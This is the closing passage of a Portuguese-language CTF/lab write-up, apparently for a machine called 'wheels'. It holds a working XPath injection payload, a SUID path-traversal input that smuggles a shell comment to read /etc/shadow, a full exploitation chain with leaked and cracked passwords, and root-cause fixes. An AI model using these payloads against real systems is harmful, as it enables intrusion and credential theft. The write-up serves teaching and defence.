os dois painéis para não confundir sintaxe XPath com encoding HTTP.

O payload funcional desta sessão foi transportado como:

```text
work=%27%29%5D%7C%2F%2Fpassword%00
```

Árvore de troubleshooting:

```text
302 para login.php
└─ sessão ausente/expirada → refazer login e atualizar Cookie

Access Denied
└─ conta não usa @wheels.service → registrar conta corporativa

200 + No users were found
├─ action ausente → adicionar action=search
└─ payload codificado incorretamente → conferir Inspector

Warning SimpleXMLElement::xpath()
└─ transporte funciona, sintaxe XPath está incompleta → balancear aspas/parênteses

200 + seis linhas
└─ oráculo confirmou a injeção
```

Camadas: o navegador/Burp codifica a URL; Apache/PHP decodifica a query string; o código concatena `work`; `SimpleXMLElement::xpath()` interpreta a expressão resultante.

### Lembrete prático para o usuário

Na interface gráfica, a sequência mental é:

```text
Proxy / HTTP history
    localizar a requisição real gerada pelo navegador
        ↓
Send to Repeater
    preservar Host, Cookie e action=search
        ↓
Request / Raw + Inspector
    alterar apenas work e conferir o percent-encoding
        ↓
Response / Raw
    procurar warnings, nomes e senhas
        ↓
Response / Render
    confirmar visualmente a mudança na tabela
```

Não comece pelo payload mais complexo. Primeiro envie o baseline, depois um
apóstrofo, depois a condição booleana e, por último, a união com `//password`.
Essa ordem permite identificar exatamente em qual camada ocorreu uma falha.

## Troubleshooting

| Sintoma real | Causa | Correção que funcionou |
|---|---|---|
| XPath no login retornou erro normal | vetor estava no filtro do portal | usar fluxo de registro e chegar a `work` |
| Conta registrada recebeu `Access Denied` | e-mail `@example.test` não era tratado como funcionário | registrar `@wheels.service` |
| `work=car'` produziu warning | expressão intencionalmente quebrada | usar o erro como confirmação de XPath |
| Input `invalid` em `get-list` falhou | filtro exige substring permitida | colocar `employees` após comentário `#` |
| Caminho sensível seria argumento inválido sem comentário | comando passa por `/bin/sh` | usar `../../etc/shadow # employees` |

## Causa-raiz e correções

| Vulnerabilidade | Causa-raiz | Impacto observado | Correção |
|---|---|---|---|
| Autorização por domínio de e-mail | usuário escolhe atributo usado como papel | qualquer pessoa acessa portal interno | papéis server-side; verificação de convite e domínio; negar por padrão |
| XPath Injection | concatenação de `work` em XPath | leitura de usuários e senhas XML | allowlist real `car/bike`; consultas parametrizadas/variáveis XPath; não exibir warnings |
| Senhas recuperáveis | aplicação armazena senhas em texto reversível/exposto via XML | credencial SSH vazou | hash forte com Argon2id/bcrypt e segregação de identidades |
| SUID inseguro | entrada passa por `snprintf` e `system()` como root | leitura arbitrária como root | remover SUID; evitar `system`; `openat` com diretório fixo; canonicalizar e allowlist exata |
| Filtro por substring | `strstr` aceita texto extra | `# employees` vence validação | comparação exata após remover newline |
| Senha root fraca | palavra presente em rockyou | root quebrado em segundos | senha longa e aleatória; desabilitar SSH por senha para root |

## Cadeia de exploração

```text
192.168.200.202:80
  → cadastro com cyberialab@wheels.service
  → sessão PHP de funcionário
  → GET /portal.php?work=PAYLOAD_XPATH
  → XPath Injection
  → bob:Iamrockinginmyroom1212
  → SSH 22/tcp como bob
  → /opt/get-list SUID root
  → ../../etc/shadow # employees
  → hash root $6$
  → hashcat modo 1800 + rockyou
  → highschoolmusical
  → SSH como root
  → uid=0 e /root/proof.txt
```

## Checklist — o que sempre observar

- [x] Confirmar rota, interface e IP de origem antes de callbacks.
- [x] Fazer scan de todas as portas e depois scan direcionado.
- [x] Comparar resposta inválida com resposta de payload.
- [x] Distinguir SQL de XPath pela função e mensagem de erro.
- [x] Testar controles de autorização com contas que diferem em um atributo.
- [x] Preservar cookie ao testar endpoints autenticados.
- [x] Enumerar SUIDs e priorizar binários customizados.
- [x] Testar comportamento antes de desmontar o binário.
- [x] Verificar strings suspeitas com fluxo real no disassembly.
- [x] Separar path traversal, filtro de substring e interpretação do shell.
- [x] Identificar formato de hash pelo prefixo antes de escolher modo.
- [x] Validar root com `id`, não somente pelo prompt.
- [x] Descobrir flags com `ls` antes de ler.

## Glossário

| Termo | Definição |
|---|---|
| Apache | servidor HTTP usado pelo alvo |
| Argon2id | algoritmo moderno para hashing de senhas |
| bcrypt | algoritmo de hashing de senhas |
| callback | conexão ou requisição de retorno ao atacante |
| cookie | dado de estado HTTP; aqui contém `PHPSESSID` |
| digest | saída de uma função hash |
| ELF | formato de executável comum em Linux |
| EUID | Effective User ID; identidade usada em checagens de acesso |
| fingerprint | identificação por características observáveis |
| GET | método HTTP que envia parâmetros na URL |
| hash | transformação unidirecional usada para verificação |
| hashcat | ferramenta de recuperação de senhas por teste de candidatos |
| ICMP | protocolo usado pelo `ping` |
| NUL | byte zero usado como terminador em APIs C |
| NSE | Nmap Scripting Engine |
| Obsidian | aplicativo de notas Markdown |
| OpenSSH | implementação de cliente/servidor SSH |
| path traversal | uso de caminhos como `../` para sair do diretório esperado |
| PHP | linguagem server-side da aplicação |
| PHPSESSID | identificador da sessão PHP |
| PIE | executável independente de posição |
| POST | método HTTP que normalmente envia dados no corpo |
| potfile | banco local de hashes já quebrados pelo hashcat |
| Proxy | intermediário que observa/modifica HTTP |
| Repeater | ferramenta do Burp para repetir requisições |
| salt | valor aleatório incluído no cálculo do hash |
| SHA-512 crypt | formato de hash Unix identificado por `$6$` |
| SGID | bit que executa com grupo efetivo do proprietário |
| shell | interpretador de comandos; aqui `/bin/sh` |
| SSH | protocolo de acesso remoto seguro |
| SUID | bit que executa com UID efetivo do proprietário |
| SQL | linguagem de consulta para bancos relacionais |
| stdin | entrada padrão de um processo |
| substring | sequência contida dentro de outra string |
| system() | função C que entrega uma string ao shell |
| TCP | protocolo de transporte orientado a conexão |
| UID | identificador numérico de usuário |
| URL encoding | representação percentual de bytes em URL |
| VPN | rede privada usada para alcançar o laboratório |
| XML | formato hierárquico de dados |
| XPath | linguagem de seleção de nós XML |
| XPath Injection | alteração de consulta XPath por entrada não neutralizada |

## Auditoria final

| Bloco | Item | Status | Ação tomada |
|---|---|---|---|
| A | A1 Frontmatter | ✅ | campos obrigatórios presentes |
| A | A2 Índice | ✅ | links para fases principais |
| A | A3 Pré-requisitos | ✅ | antes da Fase 1 |
| A | A4 Como pensar | ✅ | fluxo completo antes dos comandos |
| A | A5 Glossário | ✅ | tabela ao final |
| A | A6 Checklist | ✅ | seção própria |
| A | A7 Causa-raiz | ✅ | vulnerabilidade, causa e correção |
| B | B1 Frases de decisão | ✅ | evidência e saída antecedem decisões |
| B | B2 Variáveis shell | ✅ | comandos usam valores reais |
| B | B3 Truncamentos | ✅ | todos marcados explicitamente |
| B | B4 Tabelas de parâmetros | ✅ | comandos novos explicados |
| B | B5 Caminhos | ✅ | `ls`/`find` precedem leituras sensíveis |
| B | B6 Scripts externos | ✅ | nenhum script externo usado |
| B | B7 Comandos sensíveis | ✅ | avisos inline para `sshpass` |
| B | B8 Fontes externas | ✅ | URLs completas presentes |
| B | B9 Operadores shell | ✅ | pipes, redirecionamentos e separadores explicados |
| B | B10 Payload remoto | ✅ | transporte e máquina rotulados |
| B | B11 Callbacks | ✅ | nenhum callback usado |
| B | B12 Artefatos | ✅ | caminhos, conteúdo e verificação documentados |
| B | B13 Vetor final | ✅ | tentativas e técnica vencedora distintas |
| B | B14 Valores ambientais | ✅ | IP/interface têm origem |
| C | C1/C2 Glossário | ✅ | termos técnicos relevantes definidos |
| D | D1 Linearidade | ✅ | resultados aparecem antes do uso |
| D | D2 Flags | ✅ | `ls` precede `cat` |
| D | D3 Transporte | ✅ | SSH/curl completos antes das interpretações |
| E | E1 Objetivo das ferramentas | ✅ | primeira aparição contextualizada |
| E | E2 Ferramentas vs. pré-requisitos | ✅ | tabela consistente |
| F | F1 Leitor frio | ✅ | máquina, processo e saída identificados |
| F | F2 Reprodução | ✅ | sessões, arquivos e credenciais em ordem |
| F | F3 Pensamento ofensivo | ✅ | observação, hipótese, teste, resultado e decisão |
| F | F4 Interpretação | ✅ | camadas e símbolos explicados |
| F | F5 Burp Suite | ✅ | alternativa didática marcada como não executada |
